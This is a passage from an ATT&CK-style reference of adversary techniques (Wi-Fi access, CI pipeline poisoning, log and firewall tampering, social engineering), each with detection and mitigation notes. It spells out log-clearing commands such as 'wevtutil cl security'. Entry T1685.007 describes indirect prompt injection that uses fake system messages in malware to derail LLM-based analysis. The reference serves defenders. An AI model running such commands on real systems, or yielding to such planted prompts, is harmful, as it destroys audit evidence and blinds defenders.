Read more: https://attack.mitre.org/techniques/T1668

## T1669: Wi-Fi Networks
names: t1669; wi-fi networks
Tactic: initial access
Adversaries may gain initial access to target systems by connecting to wireless networks. They may accomplish this by exploiting open Wi-Fi networks used by target devices or by accessing secured Wi-Fi networks — requiring Valid Accounts — belonging to a target organization. Establishing a connection to a Wi-Fi access point requires a certain level of proximity to both discover and maintain a stable network connection.
Detect: Detects unauthorized wireless associations by monitoring wpa_supplicant logs, NetworkManager events, and system calls related to interface state changes.
Prevent:
- Multi-factor Authentication: Harden access requirements for Wi-Fi networks through using two or more pieces of evidence to authenticate, such as a username and password in addition to a token from a physical smart card or token generator.
- Network Segmentation: Network segmentation can be used to isolate infrastructure components that do not require broad network access.
- Encrypt Sensitive Information: Ensure that all wired and/or wireless traffic is encrypted appropriately.
Read more: https://attack.mitre.org/techniques/T1669

## T1671: Cloud Application Integration
names: t1671; cloud application integration
Tactic: persistence
Adversaries may achieve persistence by leveraging OAuth application integrations in a software-as-a-service environment. Adversaries may create a custom application, add a legitimate application into the environment, or even co-opt an existing integration to achieve malicious ends.
OAuth is an open standard that allows users to authorize applications to access their information on their behalf. In a SaaS environment such as Microsoft 365 or Google Workspace, users may integrate applications to improve their workflow and achieve tasks.
Detect: Detects suspicious OAuth application integrations within Office 365 or Google Workspace environments, such as new app registrations, unexpected consent grants, or privilege assignments.
Prevent:
- Disable or Remove Feature or Program: Do not allow users to add new application integrations into a SaaS environment.
- Audit: Periodically review SaaS integrations for unapproved or potentially malicious applications.
Read more: https://attack.mitre.org/techniques/T1671

## T1673: Virtual Machine Discovery
names: t1673; virtual machine discovery
Tactic: discovery
An adversary may attempt to enumerate running virtual machines (VMs) after gaining access to a host or hypervisor. For example, adversaries may enumerate a list of VMs on an ESXi hypervisor using a Hypervisor CLI such as esxcli or vim-cmd (e.g. esxcli vm process list or vim-cmd vmsvc/getallvms). Adversaries may also directly leverage a graphical user interface, such as VMware vCenter, in order to view virtual machines on a host.
Adversaries may use the information from Virtual Machine Discovery during discovery to shape follow-on behaviors. Subsequently discovered VMs may be leveraged for follow-on activities such as Service Stop or Data Encrypted for Impact.
Detect: Detects attempts to enumerate VMs via hypervisor tools like virsh, VBoxManage, or qemu-img.
Read more: https://attack.mitre.org/techniques/T1673

## T1674: Input Injection
names: t1674; input injection
Tactic: execution
Adversaries may simulate keystrokes on a victim’s computer by various means to perform any type of action on behalf of the user, such as launching the command interpreter using keyboard shortcuts, typing an inline script to be executed, or interacting directly with a GUI-based application. These actions can be preprogrammed into adversary tooling or executed through physical devices such as Human Interface Devices (HIDs).
For example, adversaries have used tooling that monitors the Windows message loop to detect when a user visits bank-specific URLs. If detected, the tool then simulates keystrokes to open the developer console or select the address bar, pastes malicious JavaScript from the clipboard, and executes it - enabling manipulation of content within the browser, such as replacing bank account numbers during transactions.
Detect: Detects USB HID device enumeration under /sys/bus/usb/devices/ and rapid keystroke injection resulting in command execution such as bash or Python scripts launched without interactive user activity.
Prevent:
- Limit Hardware Installation: Limit the use of USB devices and removable media within a network.
- Execution Prevention: Denylist scripting and use application control where appropriate.
Read more: https://attack.mitre.org/techniques/T1674

## T1675: ESXi Administration Command
names: t1675; esxi administration command
Tactic: execution
Adversaries may abuse ESXi administration services to execute commands on guest machines hosted within an ESXi virtual environment. Persistent background services on ESXi-hosted VMs, such as the VMware Tools Daemon Service, allow for remote management from the ESXi server. The tools daemon service runs as vmtoolsd.exe on Windows guest operating systems, vmware-tools-daemon on macOS, and vmtoolsd on Linux.
Adversaries may leverage a variety of tools to execute commands on ESXi-hosted VMs – for example, by using the vSphere Web Services SDK to programmatically execute commands and scripts via APIs such as StartProgramInGuest, ListProcessesInGuest, ListFileInGuest, and InitiateFileTransferFromGuest. This may enable follow-on behaviors on the guest VMs, such as File and Directory Discovery, Data from Local System, or OS Credential Dumping.
Detect: Detects anomalous usage of ESXi Guest Operations APIs such as StartProgramInGuest, ListProcessesInGuest, ListFileInGuest, or InitiateFileTransferFromGuest.
Prevent:
- User Account Management: If not required, restrict the permissions of users to perform Guest Operations on ESXi-hosted VMs.
Read more: https://attack.mitre.org/techniques/T1675

## T1677: Poisoned Pipeline Execution
names: t1677; poisoned pipeline execution
Tactic: execution
Adversaries may manipulate continuous integration / continuous development (CI/CD) processes by injecting malicious code into the build process. There are several mechanisms for poisoning pipelines:
* In a <b>Direct Pipeline Execution</b> scenario, the threat actor directly modifies the CI configuration file (e.g., gitlab-ci.yml in GitLab). They may include a command to exfiltrate credentials leveraged in the build process to a remote server, or to export them as a workflow artifact.
* In an <b>Indirect Pipeline Execution</b> scenario, the threat actor injects malicious code into files referenced by the CI configuration file. These may include makefiles, scripts, unit tests, and linters.
Detect: Detects anomalous CI/CD workflow execution originating from forked repositories, with pull request (PR) metadata or commit messages containing suspicious patterns (e.g., encoded payloads), coupled with the use of insecure pipeline triggers like pull_request_target or excessive API usage of CI/CD secrets.
Prevent:
- User Account Management: Ensure that CI/CD pipelines only have permissions they require to complete their operations.
- Software Configuration: Where possible, avoid allowing pipelines to run unreviewed code.
Read more: https://attack.mitre.org/techniques/T1677

## T1678: Delay Execution
names: t1678; delay execution
Tactic: stealth
Adversaries may employ various time-based methods to evade detection and analysis. These techniques often exploit system clocks, delays, or timing mechanisms to obscure malicious activity, blend in with benign activity, and avoid scrutiny. Adversaries can perform this behavior within virtualization/sandbox environments or natively on host systems.
Detect: Shell scripts or binaries invoking repeated 'sleep', 'ping', or low-level syscalls (e.g., nanosleep) in short-lived execution chains with no user or system interaction.
Read more: https://attack.mitre.org/techniques/T1678

## T1679: Selective Exclusion
names: t1679; selective exclusion
Tactic: stealth
Adversaries may intentionally exclude certain files, folders, directories, file types, or system components from encryption or tampering during a ransomware or malicious payload execution. Some file extensions that adversaries may avoid encrypting include .dll, .exe, and .lnk.
Adversaries may perform this behavior to avoid alerting users, to evade detection by security tools and analysts, or, in the case of ransomware, to ensure that the system remains operational enough to deliver the ransom notice.
Exclusions may target files and components whose corruption would cause instability, break core services, or immediately expose the attack. By carefully avoiding these areas, adversaries maintain system responsiveness while minimizing indicators that could trigger alarms or otherwise inhibit achieving their goals.
Detect: A process with no prior history or outside of known whitelisted tools initiates file or registry modifications to configure exclusion rules for antivirus, backup, or file-handling systems.
Read more: https://attack.mitre.org/techniques/T1679

## T1680: Local Storage Discovery
names: t1680; local storage discovery
Tactic: discovery
Adversaries may enumerate local drives, disks, and/or volumes and their attributes like total or free space and volume serial number. This can be done to prepare for ransomware-related encryption, to perform Lateral Movement, or as a precursor to Direct Volume Access.
On ESXi systems, adversaries may use Hypervisor CLI commands such as esxcli to list storage connected to the host as well as .vmdk files.
On Windows systems, adversaries can use wmic logicaldisk get to find information about local network drives. They can also use Get-PSDrive in PowerShell to retrieve drives and may additionally use Windows API functions such as GetDriveType.
Detect: Abnormal use of lsblk, fdisk -l, lshw -class disk, or parted by non-admin users or within non-interactive shells suggests suspicious disk enumeration activity.
Read more: https://attack.mitre.org/techniques/T1680

## T1681: Search Threat Vendor Data
names: t1681
Tactic: reconnaissance
Threat actors may seek information/indicators from closed or open threat intelligence sources gathered about their own campaigns, as well as those conducted by other adversaries that may align with their target industries, capabilities/objectives, or other operational concerns. These reports may include descriptions of behavior, detailed breakdowns of attacks, atomic indicators such as malware hashes or IP addresses, timelines of a group’s activity, and more. Adversaries may change their behavior when planning their future operations.
Adversaries have been observed replacing atomic indicators mentioned in blog posts in under a week. Adversaries have also been seen searching for their own domain names in threat vendor data and then taking them down, likely to avoid seizure or further investigation.
Detect: Much of this activity may have a very high occurrence and associated false positive rate, as well as potentially taking place outside the visibility of the target organization, making detection difficult for defenders.
Prevent:
- Pre-compromise: This technique cannot be easily mitigated with preventive controls since it is based on behaviors performed outside of the scope of enterprise defenses and controls.
Read more: https://attack.mitre.org/techniques/T1681

## T1682: Query Public AI Services
names: t1682
Tactic: reconnaissance
Adversaries may query publicly accessible artificial intelligence (AI) services, such as large language models (LLMs), to support targeting and operations. In addition to searching websites or databases directly (i.e., Search Open Websites/Domains), adversaries may use AI services to synthesize, aggregate, and analyze publicly available information at scale. This may include identifying individuals or organizations to target, researching organizational structures and personnel, identifying technologies used by target organizations, researching business relationships to develop plausible pretexts for Social Engineering approaches, identifying contact information for use in Phishing or Phishing for Information, or gathering derogatory or sensitive information about individuals that may be used for extortion or coercion.
Detect: Much of this takes place outside the visibility of the target organization, making detection difficult for defenders.
Prevent:
- Pre-compromise: This technique cannot be easily mitigated with preventive controls since it is based on behaviors performed outside of the scope of enterprise defenses and controls.
Read more: https://attack.mitre.org/techniques/T1682

## T1683: Generate Content
names: t1683
Tactic: resource development
Adversaries may create or generate content to support targeting and operations. This content may be used to establish personas, impersonate known individuals or organizations, and support Social Engineering, fraud, or influence activities. Written materials, audio, images, video, or other media may be developed and tailored to the target and objective.
Content development may occur prior to or during an operation. Adversaries may develop or generate content in-house, source it through third parties, or produce it using AI-assisted tools. Adversaries may use AI to research targets, develop pretexts, and better understand the organizations and individuals they intend to target or deceive prior to generating content (i.e., Query Public AI Services); for obtaining access to AI tools used in content generation, see Artificial Intelligence.
Detect: Much of this takes place outside the visibility of the target organization, making detection difficult for defenders.
Prevent:
- Pre-compromise: This technique cannot be easily mitigated with preventive controls since it is based on behaviors performed outside of the scope of enterprise defenses and controls.
Read more: https://attack.mitre.org/techniques/T1683

## T1683.001: Generate Content: Written Content
names: t1683.001
Tactic: resource development
Adversaries may create or tailor written materials to support targeting and malicious operations. Content may include phishing lures, fraudulent financial communications, fabricated job postings, fabricated employment credentials and documentation, decoy documents, social media persona content, and supporting narratives used to sustain fabricated personas over time. Content may be authored manually, commissioned through third parties, or produced using AI-assisted tools.
Written materials may impersonate legitimate government correspondence, diplomatic communications, or internal organizational documents to support targeting efforts. AI-assisted tools may also be used to tailor content to specific targets, industries, or regions. For example, adversaries may leverage AI to translate content into a target's native language or mimic the communication style of trusted senders.
Detect: Much of this takes place outside the visibility of the target organization, making detection difficult for defenders.
Prevent:
- Pre-compromise: This technique cannot be easily mitigated with preventive controls since it is based on behaviors performed outside of the scope of enterprise defenses and controls.
Read more: https://attack.mitre.org/techniques/T1683/001

## T1683.002: Generate Content: Audio-Visual Content
names: t1683.002
Tactic: resource development
Adversaries may create or manipulate audio, image, and video content to support targeting and malicious operations. Adversaries may also use synthetic voice recordings, real-time altered audio or video during live interactions, fabricated profile photos and identity documents, or video content depicting fabricated or impersonated individuals.
Content may be produced manually through editing tools, generated using AI-assisted tools, or produced using third-party synthetic services. AI-assisted tools have enabled adversaries to produce synthetic media at scale and generate content that is more difficult to identify as inauthentic.
Audio-visual content produced through these methods may be used in support of other techniques, such as Phishing, Spearphishing via Service, Phishing for Information, Internal Spearphishing, Social Engineering, Financial Theft, or Establish Accounts.
Detect: Much of this takes place outside the visibility of the target organization, making detection difficult for defenders.
Prevent:
- Pre-compromise: This technique cannot be easily mitigated with preventive controls since it is based on behaviors performed outside of the scope of enterprise defenses and controls.
Read more: https://attack.mitre.org/techniques/T1683/002

## T1684: Social Engineering
names: t1684; social engineering
Tactic: stealth
Adversaries may use social engineering techniques to influence users to take actions that result in unauthorized access, approval of changes, disclosure of sensitive information, or execution of adversary-supplied instructions (i.e., introduction of malicious payloads or software), while minimizing technical indicators.
Adversaries may leverage trust-building methods across multiple channels (e.g., executive, vendor, or help desk scenarios, including AI-enabled voice interactions) to prompt user-authorized actions such as password resets, MFA changes, financial approvals, or the disclosure of sensitive information. Adversaries may also leverage common business communications and workflows such as email, collaboration platforms, voice communications, recruiting processes, help desk interactions, and SaaS consent mechanisms to make malicious requests appear routine and legitimate.
Detect: Detects users executing commands copied from chats, tickets, or emails, including curl|bash patterns, shell script launches from temp directories, credential changes, or SSH key additions shortly after communication events.
Prevent:
- Account Use Policies: Adds verification for helpdesk resets, approvals, and app consents commonly targeted by impersonation.
- Audit: Enables correlation of email/identity/SaaS/endpoint activity that appears legitimate.
- User Training: Reduces success of phishing/vishing/impersonation and modern “human interface” lures.
Read more: https://attack.mitre.org/techniques/T1684

## T1684.001: Social Engineering: Impersonation
names: t1684.001; impersonation
Tactic: stealth
Adversaries may impersonate a trusted person or organization in order to persuade and trick a target into performing some action on their behalf. For example, adversaries may communicate with victims (via Phishing for Information, Phishing, or Internal Spearphishing) while impersonating a known sender such as an executive, colleague, or third-party vendor. Established trust can then be leveraged to accomplish an adversary’s ultimate goals, possibly against multiple victims.
In many cases of business email compromise or email fraud campaigns, adversaries use impersonation to defraud victims -- deceiving them into sending money or divulging information that ultimately enables Financial Theft.
Detect: Monitor mail server logs (Postfix, Sendmail, Exim) for anomalous From headers mismatching authenticated SMTP identities.
Prevent:
- User Training: Train users to be aware of impersonation tricks and how to counter them, for example confirming incoming requests through an independent platform like a phone call or in-person, to reduce risk.
- Threat Intelligence Program: Threat intelligence helps defenders and users be aware of and defend against common lures and active campaigns that have been used for impersonation.
Read more: https://attack.mitre.org/techniques/T1684/001

## T1684.002: Social Engineering: Email Spoofing
names: t1684.002; email spoofing
Tactic: stealth
Adversaries may fake, or spoof, a sender’s identity by modifying the value of relevant email headers in order to establish contact with victims under false pretenses. In addition to actual email content, email headers (such as the FROM header, which contains the email address of the sender) may also be modified. Email clients display these headers when emails appear in a victim's inbox, which may cause modified emails to appear as if they were from the spoofed entity.
Detect: Detects spoofed emails by analyzing mail server logs (e.g., Postfix, Sendmail) for mismatched header fields, failed SPF/DKIM checks, and anomalies in SMTP proxy logs.
Prevent:
- Software Configuration: Use anti-spoofing and email authentication mechanisms to filter messages based on validity checks of the sender domain (using SPF) and integrity of messages (using DKIM).
Read more: https://attack.mitre.org/techniques/T1684/002

## T1685: Disable or Modify Tools
names: t1685; disable or modify tools
Tactic: defense impairment
Adversaries may disable, degrade, or tamper with security tools or applications (e.g., endpoint detection and response (EDR) tools, intrusion detection systems (IDS), antivirus, logging agents, sensors, etc.) to impair or reduce visibility of defensive capabilities. This may include stopping specific services, killing processes, modifying or deleting tool configuration files and Registry keys, or preventing tools from updating. This may also include impairing defenses more broadly by disrupting preventative, detection, and response mechanisms across host, network, and cloud environments.
Detect: Detects kill/systemctl/service commands against EDR, auditd, falco, osquery, rsyslog, journald, or agent processes; configuration edits disabling startup; module unload attempts; abrupt cessation of logs after privileged shell execution.
Prevent:
- User Account Management: Ensure proper user permissions are in place to prevent adversaries from disabling or interfering with security services.
- Audit: Periodically verify that tools are functioning appropriately – for example, that all expected hosts with EDRs or monitoring agents are checking in to the central console.
- Restrict File and Directory Permissions: Ensure proper process and file permissions are in place to prevent adversaries from disabling or interfering with security services.
- Disable or Remove Feature or Program: Consider removing previous versions of tools that are unnecessary to the environment when possible.
Read more: https://attack.mitre.org/techniques/T1685

## T1685.001: Disable or Modify Tools: Disable or Modify Windows Event Log
names: t1685.001; disable or modify windows event log
Tactic: defense impairment
Adversaries may disable or modify the Windows Event Log to limit data that can be leveraged for detections and audits. Windows Event Log records user and system activity such as login attempts and process creation. This data is used by security tools and analysts to generate detections.
The EventLog service maintains event logs from various system components and applications. By default, the service automatically starts when a system powers on. An audit policy, maintained by the Local Security Policy (secpol.msc), defines which system events the EventLog service logs. Security audit policy settings can be changed by running secpol.msc, then navigating to Security Settings\Local Policies\Audit Policy for basic audit policy settings or Security Settings\Advanced Audit Policy Configuration for advanced audit policy settings. auditpol.exe may also be used to set audit policies.
Detect: Detection of attempts to disable or tamper with Windows Event Logging.
Prevent:
- User Account Management: Ensure proper user permissions are in place to prevent adversaries from disabling or interfering with logging.
- Audit: Consider periodic review of auditpol settings for Administrator accounts and perform dynamic baselining on SIEM(s) to investigate potential malicious activity.
- Restrict Registry Permissions: Ensure proper Registry permissions are in place to prevent adversaries from disabling or interfering logging.
- Restrict File and Directory Permissions: Ensure proper process and file permissions are in place to prevent adversaries from disabling or interfering with logging or deleting or modifying .evtx logging files.
Read more: https://attack.mitre.org/techniques/T1685/001

## T1685.002: Disable or Modify Tools: Disable or Modify Cloud Log
names: t1685.002; disable or modify cloud log
Tactic: defense impairment
An adversary may disable or modify cloud logging capabilities and integrations to limit what data is collected on their activities and avoid detection. Cloud environments allow for collection and analysis of audit and application logs that provide insight into what activities a user does within the environment. If an adversary has sufficient permissions, they can disable or modify logging to avoid detection of their activities.
Detect: Cloud API events where logging services are stopped, deleted, or modified in a way that disables audit visibility.
Prevent:
- User Account Management: Configure default account policy to enable logging.
Read more: https://attack.mitre.org/techniques/T1685/002

## T1685.003: Disable or Modify Tools: Modify or Spoof Tool UI
names: t1685.003; modify or spoof tool ui
Tactic: defense impairment
Adversaries may spoof or manipulate security tool user interfaces (UIs) to falsely indicate tools are functioning normally and delay detection and response.
Adversaries may present misleading or falsified security tool interfaces (UIs) that display normal or healthy status indicators, even when underlying security tools have been disabled, degraded, or otherwise tampered with. Security tools typically provide visibility into system health, alerting, and operational status; by misrepresenting this information, adversaries can undermine defender trust in these signals and obscure the true security posture of the system.
Detect: Monitoring for discrepancies between system daemon/service state and reported health messages (e.g., syslog shows AV/IDS daemon stopped, but spoofed messages claim it is still running).
Prevent:
- Execution Prevention: Use application controls to mitigate installation and use of payloads that may be utilized to spoof security alerting.
Read more: https://attack.mitre.org/techniques/T1685/003

## T1685.004: Disable or Modify Tools: Disable or Modify Linux Audit System Log
names: t1685.004; disable or modify linux audit system log
Tactic: defense impairment
Adversaries may disable or modify the Linux Audit system to hide malicious activity and avoid detection. Linux admins use the Linux Audit system to track security-relevant information on a system. The Linux Audit system operates at the kernel-level and maintains event logs on application and system activity such as process, network, file, and login events based on pre-configured rules.
Often referred to as auditd, this is the name of the daemon used to write events to disk and is governed by the parameters set in the audit.conf configuration file. Two primary ways to configure the log generation rules are through the command line auditctl utility and the file /etc/audit/audit.rules, containing a sequence of auditctl commands loaded at boot time.
Detect: Disabling or modifying the Linux Audit system through process termination (auditd killed), service management (systemctl stop auditd), or tampering with rule/configuration files (/etc/audit/audit.rules, audit.conf).
Prevent:
- User Account Management: An adversary must already have root level access on the local system to make full use of this technique; be sure to restrict users and accounts to the least privileges they require.
- Audit: Routinely check account role permissions to ensure only expected users and roles have permission to modify logging settings.
Read more: https://attack.mitre.org/techniques/T1685/004

## T1685.005: Disable or Modify Tools: Clear Windows Event Logs
names: t1685.005; clear windows event logs
Tactic: defense impairment
Adversaries may clear Windows Event Logs to hide the activity of an intrusion. Windows Event Logs are a record of a computer's alerts and notifications. There are three system-defined sources of events: System, Application, and Security, with five event types: Error, Warning, Information, Success Audit, and Failure Audit.
With administrator privileges, the event logs can be cleared with the following utility commands:
* wevtutil cl system
* wevtutil cl application
* wevtutil cl security
These logs may also be cleared through other mechanisms, such as the event viewer GUI or PowerShell. For example, adversaries may use the PowerShell command Remove-EventLog -LogName Security to delete the Security EventLog and after reboot, disable future logging. Note: events may still be generated and logged in the .evtx file between the time the command is run and the reboot.
Detect: Detects behavioral sequence where an adversary gains elevated privileges and clears event logs using native binaries (e.g., wevtutil), PowerShell, or direct file deletion of .evtx files.
Prevent:
- Remote Data Storage: Automatically forward events to a log server or data repository to prevent conditions in which the adversary can locate and manipulate data on the local system.
- Encrypt Sensitive Information: Obfuscate/encrypt event files locally and in transit to avoid giving feedback to an adversary.
- Restrict File and Directory Permissions: Protect generated event files that are stored locally with proper permissions and authentication and limit opportunities for adversaries to increase privileges by preventing Privilege Escalation opportunities.
Read more: https://attack.mitre.org/techniques/T1685/005

## T1685.006: Disable or Modify Tools: Clear Linux or Mac System Logs
names: t1685.006; clear linux or mac system logs
Tactic: defense impairment
Adversaries may clear system logs to hide evidence of an intrusion. macOS and Linux both keep track of system or user-initiated actions via system logs. The majority of native system logging is stored under the /var/log/ directory. Subfolders in this directory categorize logs by their related functions, such as:
* /var/log/messages:: General and system-related messages
* /var/log/secure or /var/log/auth.log: Authentication logs
* /var/log/utmp or /var/log/wtmp: Login records
* /var/log/kern.log: Kernel logs
* /var/log/cron.log: Crond logs
* /var/log/maillog: Mail server logs
* /var/log/httpd/: Web server access and error logs
Detect: Detects log-clearing behavior by correlating suspicious command execution targeting log files under /var/log/, anomalous deletions or truncations of system logs, and unusual child processes (e.g., shell pipelines or redirections).
Prevent:
- Restrict File and Directory Permissions: Protect generated event files that are stored locally with proper permissions and authentication and limit opportunities for adversaries to increase privileges by preventing Privilege Escalation opportunities.
- Remote Data Storage: Automatically forward events to a log server or data repository to prevent conditions in which the adversary can locate and manipulate data on the local system.
- Encrypt Sensitive Information: Obfuscate/encrypt event files locally and in transit to avoid giving feedback to an adversary.
Read more: https://attack.mitre.org/techniques/T1685/006

## T1685.007: Disable or Modify Tools: Impair Autonomous Defenses
names: t1685.007; impair autonomous defenses
Tactic: defense impairment
Adversaries may use methods like Indirect Prompt Injection to disrupt, disable, or otherwise impair autonomous defensive capabilities such as LLM-assisted processing of malware, artifacts, or activity. This behavior may cause a system to ignore data, fail to alert on malicious activity, abort analysis, or to be disabled completely.
Adversaries may include content in malware implants that mimic an LLM prompt scaffold that contains fake system messages in order to convince the LLM that it has encountered an error. Depending on the type of error, the LLM may abort analysis, truncate, or refuse to continue. Adversaries may also embed prompts in malware intended to stop agents or systems from analyzing the malware.
Detect: An analyst observes an autonomous defensive system ingest an adversary-controlled artifact, message, or other lower-trust content during a security workflow.
Prevent:
- Execution Prevention: Prevent content contained within an artifact under analysis from directly controlling the analysis workflow, terminating analysis, altering required analysis stages, or initiating unrelated tools and actions.
- Restrict File and Directory Permissions: Limit AI-assisted analysis systems to the files and directories required for analysis and prevent artifacts under investigation from modifying agent configuration, instruction files, analysis state, or other trusted AI application resources.
- Audit: Require AI-assisted security analysis workflows to preserve analysis status, artifact provenance, tool execution, termination reason, and completion state so that incomplete or unexpectedly redirected analysis can be independently identified and reviewed.
- Privileged Account Management: Prevent AI-assisted analysis agents from exercising privileged capabilities solely as a consequence of artifact-derived instructions.
Read more: https://attack.mitre.org/techniques/T1685/007

## T1686: Disable or Modify System Firewall
names: t1686; disable or modify system firewall
Tactic: defense impairment
Adversaries may disable or modify host-based or network firewalls to impair defensive mechanisms and enable further action. Once an adversary has gathered sufficient privileges, they can tamper with firewall services, policies, or rule sets to remove restrictions on inbound or outbound traffic. For example, this may include turning off firewall profiles, altering existing rules to permit previously blocked ports or protocols, or adding new rules that create covert communication paths (e.g., adding a new firewall rule for a well-known protocol (such as RDP) using a non-traditional and potentially less secure port).
Adversaries may disable or modify firewalls using different behaviors, depending on the platform. For example, in ESXi, firewall rules may be modified directly via the esxcli (e.g., via esxcli network firewall set) or via the vCenter user interface.
Detect: Detection of iptables, nftables, or firewalld rule modifications.
Prevent:
- Audit: Routinely check account role permissions to ensure only expected users and roles have permission to modify system firewalls.
- Restrict Registry Permissions: Ensure proper Registry permissions are in place to prevent adversaries from disabling or modifying firewall settings.
- Restrict File and Directory Permissions: Ensure proper process and file permissions are in place to prevent adversaries from disabling or modifying firewall settings.
- User Account Management: Ensure proper user permissions are in place to prevent adversaries from disabling or modifying firewall settings.
Read more: https://attack.mitre.org/techniques/T1686

## T1686.001: Disable or Modify System Firewall: Cloud Firewall
names: t1686.001; cloud firewall
Tactic: defense impairment
Adversaries may disable or modify a firewall within a cloud environment to bypass controls that limit access to cloud resources.
Cloud environments typically utilize restrictive security groups and firewall rules that only allow network activity from trusted IP addresses via expected ports and protocols. An adversary with appropriate permissions may introduce new firewall rules or policies to allow access into a victim cloud environment and/or move laterally from the cloud control plane to the data plane.
For example, an adversary may use a script or utility that creates new ingress rules in existing security groups (or creates new security groups entirely) to allow any TCP/IP connectivity to a cloud-hosted instance. They may also remove networking limitations to support traffic associated with malicious activity (such as cryptomining).
Detect: Creation, deletion, or modification of security groups and firewall rules in cloud control plane logs that expand access to cloud resources beyond expected baselines.
Prevent:
- Audit: Routinely check account role permissions to ensure only expected users and roles have permission to modify cloud firewalls.
- User Account Management: Ensure least privilege principles are applied to Identity and Access Management (IAM) security policies.
Read more: https://attack.mitre.org/techniques/T1686/001

## T1686.002: Disable or Modify System Firewall: Network Device Firewall
names: t1686.002; network device firewall
Tactic: defense impairment
Adversaries may disable network device-based firewall mechanisms entirely or add, delete, or modify particular rules in order to bypass controls limiting network usage.
Adversaries may obtain access to devices such as routers, switches, or other perimeter/network devices and change access control lists (ACLs), security zones, or policy rules to permit otherwise blocked traffic. For example, adversaries may add new network firewall rules to allow access to all internal network subnets without restrictions. Allowing access to internal network subsets may enable unrestricted inbound/outbound connectivity or open paths for command and control and lateral movement.
Detect: Defender observes configuration changes on firewall/network appliance involving rule creation, modification, or deletion from abnormal management IPs or non-console channels (e.g., remote CLI, API).
Prevent:
- Update Software: Ensure the network firewall is up to date with security patches.
- Audit: Routinely check account role permissions to ensure only expected users and roles have permission to modify system firewalls.
- User Account Management: Ensure proper user permissions are in place to prevent adversaries from disabling or modifying firewall settings.
Read more: https://attack.mitre.org/techniques/T1686/002

## T1686.003: Disable or Modify System Firewall: Windows Host Firewall
names: t1686.003; windows host firewall
Tactic: defense impairment
Adversaries may disable or modify the Windows host firewall to bypass controls limiting network usage. This can include disabling the Windows host firewall entirely, suppressing specific profiles (domain, private, public), or adding, deleting, and modifying firewall rules to allow or restrict traffic.
Adversaries may perform these modifications through multiple mechanisms depending on the Windows operating system and access level. For example, adversaries may use command-line utilities (e.g., netsh advfirewall or PowerShell cmdlets like Set-NetFirewallProfile, New-NetFirewallRule), Windows Registry modifications (e.g., altering firewall states and rule configurations via registry keys), or the Windows Control Panel to modify firewall settings through the Windows Security interface.
Detect: Detects processes or users modifying Windows Defender Firewall profiles, policies, or rules followed by measurable network exposure changes.
Prevent:
- Restrict File and Directory Permissions: Ensure proper process and file permissions are in place to prevent adversaries from disabling or modifying firewall settings.
- Restrict Registry Permissions: Ensure proper Registry permissions are in place to prevent adversaries from disabling or modifying firewall settings.
- User Account Management: Ensure proper user permissions are in place to prevent adversaries from disabling or modifying firewall settings.
- Audit: Routinely check account role permissions to ensure only expected users and roles have permission to modify system firewalls.
Read more: https://attack.mitre.org/techniques/T1686/003

## T1687: Exploitation for Defense Impairment
names: t1687; exploitation for defense impairment
Tactic: defense impairment
Adversaries may exploit vulnerabilities in security software, infrastructure, or defensive components to degrade, disable, or otherwise continue to impair their ability to prevent, detect, or respond to malicious activity.
Adversaries may exploit a system or application vulnerability to directly interfere with defensive mechanisms. Exploitation occurs when an adversary takes advantage of a programming error in software, services, or the operating system to execute adversary-controlled code, often with the goal of weakening or disabling protections.
Vulnerabilities may exist in security tools such as antivirus, endpoint detection and response (EDR), firewalls, or other monitoring solutions. Adversaries may use prior reconnaissance or perform discovery activities (e.g., Software Discovery) to identify defensive tools present in an environment and target them for exploitation.
Detect: Detects exploitation attempts against security daemons or kernel security modules followed by daemon termination, disabled logging, module unload, audit stoppage, or reduced endpoint telemetry.
Read more: https://attack.mitre.org/techniques/T1687

## T1688: Safe Mode Boot
names: t1688; safe mode boot
Tactic: defense impairment
Adversaries may abuse Windows safe mode to disable endpoint defenses. Safe mode starts up the Windows operating system with a limited set of drivers and services. Third-party security software such as endpoint detection and response (EDR) tools may not start after booting Windows in safe mode. There are two versions of safe mode: Safe Mode and Safe Mode with Networking. It is possible to start additional services after a safe mode boot.
Adversaries may abuse safe mode to disable endpoint defenses that may not start with a limited boot. Hosts can be forced into safe mode after the next reboot via modifications to Boot Configuration Data (BCD) stores, which are files that manage boot application settings.
Detect: Abuse of safe mode via BCD modification, boot configuration utilities (bcdedit.exe, bootcfg.exe), and registry persistence under SafeBoot keys.
Prevent:
- Software Configuration: Ensure that endpoint defenses run in safe mode.
- Privileged Account Management: Restrict administrator accounts to as few individuals as possible, following least privilege principles, that may be abused to remotely boot a machine in safe mode.
Read more: https://attack.mitre.org/techniques/T1688

## T1689: Downgrade Attack
names: t1689; downgrade attack
Tactic: defense impairment
Adversaries may downgrade or use a version of system features that may be outdated, vulnerable, and/or does not support updated security controls. Downgrade attacks typically take advantage of a system’s backward compatibility to force it into less secure modes of operation.
Adversaries may downgrade and use various less-secure versions of features of a system, such as Command and Scripting Interpreter or even network protocols that can be abused to enable Adversary-in-the-Middle or Network Sniffing. For example, PowerShell versions 5+ includes Script Block Logging (SBL), which can record executed script content. However, adversaries may attempt to execute a previous version of PowerShell that does not support SBL with the intent to impair defenses while running malicious scripts that may have otherwise been detected.
Detect: Monitors execution of older or legacy interpreters (e.g., python2, bash with restricted history logging), downgrade of TLS/SSL configurations, or forced fallback to unencrypted protocols.
Prevent:
- Software Configuration: Consider implementing policies on internal web servers, such HTTP Strict Transport Security, that enforce the use of HTTPS/network traffic encryption to prevent insecure connections.
- Disable or Remove Feature or Program: Consider removing previous versions of tools that are unnecessary to the environment when possible.
Read more: https://attack.mitre.org/techniques/T1689

## T1690: Prevent Command History Logging
names: t1690; prevent command history logging
Tactic: defense impairment
Adversaries may impair command history logging to hide commands they run on a compromised system. Various command interpreters keep track of the commands users type in their terminal so that users can retrace what they have done.
On Linux and macOS, command history is tracked in a file pointed to by the environment variable HISTFILE. When a user logs off a system, this information is flushed to a file in the user's home directory called ~/.bash_history. The HISTCONTROL environment variable keeps track of what should be saved by the history command and eventually into the ~/.bash_history file when a user logs out. HISTCONTROL does not exist by default on macOS, but can be set by the user and will be respected. The HISTFILE environment variable is also used in some ESXi systems.
Detect: Detection of environment variable tampering (HISTFILE, HISTCONTROL, HISTFILESIZE) and absence of expected bash history writes.
Prevent:
- Environment Variable Permissions: Prevent users from changing the HISTCONTROL, HISTFILE, and HISTFILESIZE environment variables.
- Operating System Configuration: Make sure that the HISTCONTROL environment variable is set to “ignoredups” instead of “ignoreboth” or “ignorespace”.
Read more: https://attack.mitre.org/techniques/T1690

## T1696: Anti-Automation Evasion
names: t1696; anti-automation evasion
Tactic: stealth
